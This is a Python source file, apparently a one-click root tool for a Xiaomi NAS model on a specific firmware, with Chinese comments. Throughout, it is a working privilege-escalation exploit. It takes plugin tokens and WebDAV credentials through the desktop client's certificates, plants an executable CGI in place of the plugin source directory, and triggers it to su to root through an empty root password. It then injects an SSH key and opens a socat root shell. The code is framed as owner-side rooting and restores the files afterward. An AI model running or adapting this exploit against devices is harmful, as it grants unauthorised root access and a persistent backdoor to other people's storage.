#!/usr/bin/env python3
"""
xiaomi-nas-root.py — 小米智能存储 (RP05, 固件 1.0.10.499) 一键获取 root（插件源码目录替换）

用法:
    python xiaomi-nas-root.py <NAS_IP>                   # 立即获取 root（自动选一个已安装的第三方插件）
    python xiaomi-nas-root.py <NAS_IP> --plugin xunlei   # 指定借用哪个插件的入口
    python xiaomi-nas-root.py <NAS_IP> --restore         # 只把被改名的官方源码目录改回去（运行中断后用, 无需 root）
    python xiaomi-nas-root.py <NAS_IP> --cleanup         # 只删除本工具的临时文件（无需 root）

前置条件:
    1. 本机已安装"小米智能存储"桌面端并登录过 NAS（证书目录默认自动查找）
    2. NAS 上装有至少一个带网页入口的第三方插件（如迅雷、百度网盘）——本工具借用它的入口
    3. 依赖: python3 (标准库), 无第三方包

敏感信息说明:
    - 证书目录默认搜索常见路径; 找不到时用 --cert-dir 指定
    - 插件入口令牌与 WebDAV 密码都经 mTLS 现场获取, 只在内存里保存, 不落盘不显示
    - SSH 密钥: 若 ~/.ssh/id_ed25519_minas 不存在则现场生成, 私钥只写本机

原理 (5 步, 约半分钟):
    ① mTLS 证书 → get_access_token（插件入口令牌）+ get_pool_info（WebDAV 凭据）
    ② root payload 与 cgi 上传到自己的数据目录; cgi 打在 zip 里且成员标 0755,
       经原厂 filemgr/decompress 解压 → 得到带可执行位的文件
    ③ WebDAV 把官方插件源码目录 pluginsrc 改名挪走, 原位新建 pluginsrc/<插件>/ui/<插件>.cgi
    ④ GET /plugin/<uid>/<插件>/… （令牌认证）→ root 的 plugin.cgi 打开这个 cgi、降为 NAS 用户执行
    ⑤ cgi 开伪终端执行 su -s /bin/sh root（原厂 root 密码为空, 不提示密码）→ 以 root 运行 payload

注: 步骤③④之间（十几秒）官方插件源码目录是改名状态, 运行中的插件进程不受影响; 无论成败脚本都会
    把目录改回去并逐项校验。意外中断后重跑本脚本（或加 --restore）即可还原, 不需要 root。
    本脚本不做持久化（重启后 socat shell 与 dropbear 服务消失; SSH 公钥有意保留, 详见 USAGE.md）。
"""
import argparse
import hashlib
import io
import os
import re
import secrets
import sys
import time
import zipfile

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from minas_tool_common import (DAV_FOUND, DAV_OK, SHELL_PORT, Nas, ToolError, dav_path, die,
                              find_cert_dir, foreign_entries, list_dir, log, report_shell,
                              root_payload, ssh_key_path, verify_shell)

WORK_DIR = "minas-root-tool"                # 自己数据目录下的临时目录, 用完即删
SRC_NAME = "pluginsrc"                     # 官方（第三方）插件源码目录, 属主 root
BACKUP_PREFIX = "pluginsrc.bak-minas-"     # 改名后的名字 = 前缀 + 8 位十六进制
PREFERRED_PLUGINS = ("xunlei", "baidupan")
PLUGIN_RE = r"[A-Za-z0-9]{1,31}"
TAG = "xiaomi-nas-root"

CGI_TEMPLATE = r"""#!/bin/bash
# xiaomi-nas-root-tool 1.0.10.499 - runs as the NAS user through the stock plugin.cgi.
D="@WORK@"
printf 'Content-Type: text/plain\r\n\r\n'
echo "stage1_uid=$(id -u) user=$(id -un)"
# su insists on a controlling terminal; a cgi has none, so run it inside a pseudo-terminal.
MINAS_WORK="$D" python3 - <<'PYSU'
import os, pty, select, time

work = os.environ["MINAS_WORK"]
pid, fd = pty.fork()
if pid == 0:
    os.execv("/usr/bin/su", ["su", "-s", "/bin/sh", "root", "-c", "sh %s/r 2>&1" % work])
out, status, start = b"", None, time.time()
while time.time() - start < 60:
    ready, _, _ = select.select([fd], [], [], 0.3)
    if ready:
        try:
            data = os.read(fd, 4096)
        except OSError:
            break          # 对端全部退出后读伪终端会报 EIO
        if not data:
            break
        out += data
        if b"assword" in out:
            os.write(fd, b"\n")
    done, status = os.waitpid(pid, os.WNOHANG)
    if done:
        break
if status is None:
    # 兜底: 再等一小段, 但绝不无限阻塞 cgi
    for _ in range(100):
        time.sleep(0.3)
        done, status = os.waitpid(pid, os.WNOHANG)
        if done:
            break
print("su_exit=%s" % (os.WEXITSTATUS(status) if status is not None and os.WIFEXITED(status) else status))
print("su_output=%r" % out.decode("utf-8", "replace").strip())
PYSU
echo "done=$(cat "$D/done" 2>/dev/null)"
exit 0
"""


def build_cgi_script(work_real):
    """以 NAS 用户身份运行的 cgi: 记录身份, 在伪终端里 su 到 root 执行 payload, 回显完成标记。"""
    if not re.fullmatch(r"/[A-Za-z0-9_/-]+", work_real):
        raise ToolError("工作目录路径含不支持的字符: %s" % work_real)
    return CGI_TEMPLATE.replace("@WORK@", work_real)


def build_cgi_zip(plugin, cgi_text):
    """单成员 zip。成员标成 unix 0755: 原厂解压接口会保留归档里的权限位, WebDAV 上传则不会。"""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        info = zipfile.ZipInfo("%s.cgi" % plugin)
        info.create_system = 3                     # unix: external_attr 高 16 位才是权限
        info.external_attr = 0o100755 << 16
        info.compress_type = zipfile.ZIP_DEFLATED
        zf.writestr(info, cgi_text.encode())
    return buf.getvalue()


def access_token(nas):
    response = nas.api("plugincenter/get_access_token", {})
    token = (response.get("data") or {}).get("token")
    if not isinstance(token, str) or not token:
        raise ToolError("get_access_token 没有返回令牌 (code=%s)" % response.get("code"))
    return token


def parse_cgi_output(text):
    """cgi 正文 → {stage1_uid, su_exit, su_output, done}。"""
    fields = {}
    for line in text.replace("\r", "").split("\n"):
        key, sep, value = line.strip().partition("=")
        if sep and key in ("stage1_uid", "su_exit", "su_output", "done"):
            fields[key] = value
    return fields


def source_listing(nas, pool):
    """官方插件源码目录的指纹: 一级条目清单 + 各插件 <插件>.cgi 的 sha256。运行前后各取一次做比对。"""
    src_url = dav_path(pool, "plugin", SRC_NAME)
    entries = list_dir(nas, src_url)
    names = sorted(name for name, _ in entries)
    digests = {}
    for name in names:
        if not re.fullmatch(PLUGIN_RE, name):
            continue
        code, data = nas.dav("GET", dav_path(pool, "plugin", SRC_NAME, name, "ui", name + ".cgi"))
        digests[name] = hashlib.sha256(data).hexdigest() if code == 200 else "HTTP-%d" % code
    return names, digests


def choose_plugin(names, digests, wanted):
    """有网页入口（ui/<插件>.cgi）的插件才能借用; 默认优先迅雷/百度网盘, 否则取名字序第一个。"""
    usable = [name for name in names if not digests.get(name, "HTTP-?").startswith("HTTP-")]
    if wanted:
        if wanted not in names:
            raise ToolError("--plugin %s 不在插件源码目录里。现有条目: %s" % (wanted, ", ".join(names) or "(空)"))
        if wanted not in usable:
            raise ToolError("插件 %s 没有网页入口 (%s/ui/%s.cgi), 借用不了。可选: %s"
                            % (wanted, SRC_NAME, wanted, ", ".join(usable) or "(无)"))
        return wanted
    if not usable:
        raise ToolError("存储池里没有带网页入口的第三方插件, 无处借用入口。请先在应用商店安装迅雷或"
                        "百度网盘这类第三方插件")
    for name in PREFERRED_PLUGINS:
        if name in usable:
            return name
    return sorted(usable)[0]


def find_backups(nas, pool):
    pattern = re.compile(r"^%s[0-9a-f]{8}$" % re.escape(BACKUP_PREFIX))
    return [name for name, _ in list_dir(nas, dav_path(pool, "plugin")) if pattern.match(name)]


def fake_tree_plugin(nas, pool):
    """当前的 pluginsrc 若是本工具建的那棵树, 返回其中的插件名（空树返回 ''）; 不是则返回 None。

    本工具建的树至多长这样: pluginsrc/<插件>/ui/<插件>.cgi, 途中失败时是它的任意前缀。
    官方目录下是成整棵的插件, 不会只有这一个文件。
    """
    top = list_dir(nas, dav_path(pool, "plugin", SRC_NAME))
    if len(top) > 1:
        return None
    if not top:
        return ""
    name, is_dir = top[0]
    if not is_dir or not re.fullmatch(PLUGIN_RE, name):
        return None
    second = list_dir(nas, dav_path(pool, "plugin", SRC_NAME, name))
    if len(second) != 1 or not second[0][1] or second[0][0] != "ui":
        return None
    third = list_dir(nas, dav_path(pool, "plugin", SRC_NAME, name, "ui"))
    if len(third) > 1 or (third and (third[0][1] or third[0][0] != name + ".cgi")):
        return None
    return name


def restore_sources(nas, pool):
    """把被改名的官方插件源码目录改回原名。返回还原掉的备份目录名, 没有备份时返回 None。"""
    backups = find_backups(nas, pool)
    if not backups:
        return None
    if len(backups) > 1:
        raise ToolError("插件目录里有 %d 个本工具的备份目录 (%s), 不确定哪个是现行版本, 已停手"
                        % (len(backups), ", ".join(backups)))
    backup = backups[0]
    src_url = dav_path(pool, "plugin", SRC_NAME)
    # pluginsrc 不存在（改名后立刻中断）时直接改回即可; 存在则必须确认是本工具建的那棵树
    code, _ = nas.dav("PROPFIND", src_url + "/", extra={"Depth": "0"})
    if code in DAV_FOUND and fake_tree_plugin(nas, pool) is None:
        raise ToolError("发现上次运行留下的备份目录 %s, 但当前的 %s 不是本工具建的目录, 已停手（未删除任何东西）。"
                        "官方源码目录完好地保存在 %s" % (backup, SRC_NAME, dav_path(pool, "plugin", backup)))
    last = ""
    for _attempt in range(3):
        code, _ = nas.dav("DELETE", src_url + "/")
        if code in DAV_OK or code == 404:
            code, _ = nas.dav("MOVE", dav_path(pool, "plugin", backup) + "/",
                              extra={"Destination": src_url + "/", "Overwrite": "F"})
            if code in DAV_OK:
                log("ok", "官方插件源码目录已改回原名 (原备份名 %s)" % backup)
                return backup
            last = "把备份目录改回原名返回 HTTP %d" % code
        else:
            last = "删除本工具建的目录返回 HTTP %d" % code
        time.sleep(2)
    raise ToolError("还原官方插件源码目录失败 (%s)。官方目录仍完好: %s。重跑本脚本或加 --restore 再试"
                    % (last, dav_path(pool, "plugin", backup)))


def stage(nas, pool, plugin, work_real, payload, cgi_zip):
    """步骤②: 上传 payload 与 cgi zip, 经原厂解压接口得到带可执行位的 cgi。返回它的 WebDAV 路径。"""
    base = dav_path(pool, "data", WORK_DIR)
    code, body = nas.dav("PROPFIND", base + "/", extra={"Depth": "1"})
    if code in DAV_FOUND:
        # 只接受本工具上次没删干净的残留（暂存文件, 或上次借用别的插件时解压出的 cgi）, 不动用户的同名目录
        fixed = {base, base + "/r", base + "/p.zip", base + "/done", base + "/out", base + "/out/p"}
        others = sorted(path for path in foreign_entries(body, fixed)
                        if not (path.startswith(base + "/out/p/") and path.endswith(".cgi")))
        if others:
            raise ToolError("%s 里有不属于本工具的条目, 为避免误动用户目录已停止: %s"
                            % (base, ", ".join(others[:5])))
        code, _ = nas.dav("DELETE", base + "/")
        if code not in DAV_OK:
            raise ToolError("WebDAV DELETE %s/ 返回 %d" % (base, code))
    for url in (base + "/", base + "/out/"):
        code, _ = nas.dav("MKCOL", url)
        if code not in DAV_OK:
            raise ToolError("WebDAV MKCOL %s 返回 %d" % (url, code))
    for url, data in ((base + "/r", payload.encode()), (base + "/p.zip", cgi_zip)):
        code, _ = nas.dav("PUT", url, data)
        if code not in DAV_OK:
            raise ToolError("WebDAV PUT %s 返回 %d" % (url, code))

    response = nas.api("filemgr/decompress", {"src_path": work_real + "/p.zip",
                                              "dst_path": work_real + "/out"})
    if response.get("code") not in (0, "0", None):
        raise ToolError("filemgr/decompress 返回 code=%s result=%s" % (response.get("code"),
                                                                       response.get("result")))
    cgi_url = base + "/out/p/%s.cgi" % plugin       # 解压会在目标目录下再建一层以压缩包名命名的目录
    deadline = time.time() + 30
    while True:
        code, _ = nas.dav("PROPFIND", cgi_url, extra={"Depth": "0"})
        if code in DAV_FOUND:
            return cgi_url
        if time.time() > deadline:
            raise ToolError("解压后没有等到 %s (最后一次 HTTP %d)" % (cgi_url, code))
        time.sleep(1)


def swap_sources(nas, pool, plugin, cgi_url):
    """步骤③: 官方目录改名挪走, 原位建一棵只含本工具 cgi 的树。返回备份目录名。"""
    src_url = dav_path(pool, "plugin", SRC_NAME)
    backup = BACKUP_PREFIX + secrets.token_hex(4)
    code, _ = nas.dav("MOVE", src_url + "/", extra={"Destination": dav_path(pool, "plugin", backup) + "/",
                                                    "Overwrite": "F"})
    if code not in DAV_OK:
        raise ToolError("把官方插件源码目录改名失败 (HTTP %d), 目录未被改动" % code)
    fake = "/".join([src_url, plugin, "ui"])
    for url in (src_url + "/", src_url + "/" + plugin + "/", fake + "/"):
        code, _ = nas.dav("MKCOL", url)
        if code not in DAV_OK:
            raise ToolError("WebDAV MKCOL %s 返回 %d" % (url, code))
    code, _ = nas.dav("MOVE", cgi_url, extra={"Destination": fake + "/" + plugin + ".cgi", "Overwrite": "F"})
    if code not in DAV_OK:
        raise ToolError("把 cgi 挪进插件源码目录失败 (HTTP %d)" % code)
    return backup


def trigger(nas, plugin, token):
    """步骤④: 一个带令牌的 HTTPS 请求。返回 (HTTP 状态码, cgi 正文)。"""
    path = "/plugin/%s/%s/x%s" % (nas.uid, plugin, secrets.token_hex(4))
    try:
        code, body = nas.request(443, "GET", path, {"Authorization": token}, timeout=45)
    except OSError as exc:
        return None, "request failed: %s" % exc
    return code, body.decode("utf-8", "replace")


def run(args):
    log("step", "定位客户端证书")
    cert_dir = find_cert_dir(args.cert_dir)
    if not cert_dir:
        raise ToolError("找不到证书目录; 请用 --cert-dir 指定（桌面端安装目录下的 minasCert）")
    log("ok", cert_dir)

    nas = Nas(args.ip, cert_dir)
    log("ok", "uid=%s  server=%s" % (nas.uid, nas.server_name))

    log("step", "获取 WebDAV 凭据%s" % ("" if args.cleanup or args.restore else "与插件入口令牌")
        + " (get_pool_info%s)" % ("" if args.cleanup or args.restore else " / get_access_token"))
    nas.webdav_auth()
    log("ok", "webdav user=%s (密码不显示)" % nas.webdav_user)
    token = access_token(nas) if not (args.cleanup or args.restore) else None
    if token:
        log("ok", "插件入口令牌已取得 (%d 字符, 不显示)" % len(token))

    base = dav_path(args.pool, "data", WORK_DIR)
    if args.cleanup:
        log("step", "删除本工具的临时文件")
        remove_staging(nas, base)
        if find_backups(nas, args.pool):
            log("warn", "插件目录里还有本工具的改名备份, 官方源码目录目前不在原位: 请运行 --restore")
        return
    if args.restore:
        log("step", "还原官方插件源码目录")
        if restore_sources(nas, args.pool) is None:
            log("ok", "没有需要还原的内容 (插件目录里没有本工具的改名备份)")
        return

    log("step", "检查插件源码目录")
    try:
        present = dict(list_dir(nas, dav_path(args.pool, "plugin"))).get(SRC_NAME, False)
    except ToolError as exc:
        raise ToolError("%s。本工具借用的是第三方插件的入口, 请确认 --pool 是安装了插件的那个存储池"
                        % exc) from None
    if restore_sources(nas, args.pool):           # 上次运行中断时先改回去
        log("info", "以上为上次运行中断留下的状态, 已自动还原")
        present = True
    if not present:
        raise ToolError("存储池 %s 的插件目录下没有第三方插件源码目录 %s: 请先在应用商店安装迅雷或百度网盘"
                        "这类第三方插件" % (args.pool, SRC_NAME))
    names, digests = source_listing(nas, args.pool)
    plugin = choose_plugin(names, digests, args.plugin)
    log("ok", "借用插件入口: %s（%s/ 下共 %d 个条目）" % (plugin, SRC_NAME, len(names)))

    # 本地预检: 在 NAS 端写入任何东西之前确认 SSH 密钥可用
    key_path = ssh_key_path()
    pubkey = open(key_path + ".pub").read().strip()
    work_real = "/home/%s/%s/data/%s" % (nas.webdav_user, args.pool, WORK_DIR)
    payload = root_payload(pubkey, args.shell_port, work_real + "/done", TAG)

    log("step", "上传 root payload 与 cgi, 经原厂解压接口得到可执行文件")
    cgi_url = stage(nas, args.pool, plugin, work_real, payload, build_cgi_zip(plugin, build_cgi_script(work_real)))
    log("ok", "可执行 cgi 就位: %s" % cgi_url)

    # 目录一改, 无论后面成败还是 Ctrl+C 都必须还原; 还原再出错时把最初的原因一并带出
    failure = ""
    try:
        log("step", "改名官方插件源码目录, 换入本工具的 cgi")
        swap_sources(nas, args.pool, plugin, cgi_url)

        log("step", "触发 plugin.cgi → 以 NAS 用户运行 cgi → su → root payload")
        http_code, body_text = trigger(nas, plugin, token)
        fields = parse_cgi_output(body_text)
        marker = fields.get("done", "")
        if not marker.startswith("ok uid=0"):
            # 响应不完整时不下结论: 以 root 写进暂存目录的完成标记为准
            deadline = time.time() + (10 if http_code == 200 else 3)
            while time.time() < deadline:
                code, data = nas.dav("GET", base + "/done")
                if code == 200:
                    marker = data.decode("utf-8", "replace").strip()
                    break
                time.sleep(1)
        if not marker.startswith("ok uid=0"):
            raise ToolError(describe_failure(http_code, body_text, fields))
        log("ok", "root payload 已执行: %s" % marker)
    except (ToolError, OSError) as exc:
        failure = str(exc)
        raise
    finally:
        try:
            finish(nas, args.pool, base, (names, digests))
        except ToolError as exc:
            raise ToolError(str(exc) + ("（本次运行此前已失败: %s）" % failure if failure else "")) from None

    log("step", "验证 root 通道")
    opened, prompt_seen = verify_shell(args.ip, args.shell_port)
    if not opened:
        raise ToolError("root payload 已执行但 %d 端口未开: 设备可能缺少 socat; SSH 公钥应已注入, 可试 SSH 通道"
                        % args.shell_port)
    report_shell(args.ip, args.shell_port, key_path, prompt_seen)


def describe_failure(http_code, body_text, fields):
    first = (body_text.strip().splitlines() or ["(空)"])[0][:160]
    text = "plugin.cgi 没有完成提权 (HTTP %s, 首行: %s)" % (http_code, first)
    if fields.get("su_output"):
        text += "; su 输出: %s" % fields["su_output"][:300]
    return text


def finish(nas, pool, base, signature):
    """无论成败都执行: 把官方目录改回去并逐项校验, 再删临时文件。"""
    log("step", "还原官方插件源码目录并校验")
    restore_sources(nas, pool)
    names, digests = source_listing(nas, pool)
    if (names, digests) != signature:
        raise ToolError("还原后的插件源码目录与运行前不一致（官方目录内容未被改写, 只是改名再改回; 可能是"
                        "运行期间有插件被安装或更新）。请打开 App 检查第三方插件是否正常")
    if find_backups(nas, pool):
        raise ToolError("官方插件源码目录已改回, 但插件目录里仍有本工具的备份目录, 请运行 --restore")
    log("ok", "与运行前逐项一致（%d 个条目, %d 个 cgi 的 sha256 相同）" % (len(names), len(digests)))
    log("step", "清理临时文件")
    remove_staging(nas, base)


def remove_staging(nas, base):
    code, _ = nas.dav("DELETE", base + "/")
    if code in DAV_OK:
        log("ok", "已删除 %s" % base)
    elif code == 404:
        log("ok", "没有可清理的内容 (%s 不存在)" % base)
    else:
        log("warn", "删除 %s 失败 (HTTP %d); 可在 App 的文件管理里手动删除 %s 目录" % (base, code, WORK_DIR))


def main():
    ap = argparse.ArgumentParser(description="Xiaomi NAS one-click root (RP05, fw 1.0.10.499)")
    ap.add_argument("ip")
    ap.add_argument("--cert-dir", default=None, help="client cert dir (auto-searched by default)")
    ap.add_argument("--shell-port", type=int, default=SHELL_PORT, help="root shell 端口")
    ap.add_argument("--plugin", default=None, help="借用哪个插件的入口 (默认自动选择)")
    ap.add_argument("--pool", default="pool0", help="存储池在 WebDAV 里的一级目录名 (默认 pool0)")
    ap.add_argument("--restore", action="store_true",
                    help="只把被改名的官方插件源码目录改回去 (无需 root, 运行中断后用)")
    ap.add_argument("--cleanup", action="store_true", help="只删除本工具的临时文件 (无需 root)")
    args = ap.parse_args()
    if not re.fullmatch(r"pool[0-9]+", args.pool):
        die("--pool 只能是 pool<数字> (默认 pool0)")
    if args.plugin is not None and not re.fullmatch(PLUGIN_RE, args.plugin):
        die("--plugin 只能是字母和数字")
    if args.restore and args.cleanup:
        die("--restore 与 --cleanup 不能同时使用")
    try:
        run(args)
    except (ToolError, OSError) as exc:
        die(str(exc))
    except KeyboardInterrupt:
        print()
        log("warn", "已中断。若上面的还原步骤没有完成, 重跑本脚本或执行 --restore 即可还原官方插件源码目录。")
        sys.exit(130)


if __name__ == "__main__":
    main()
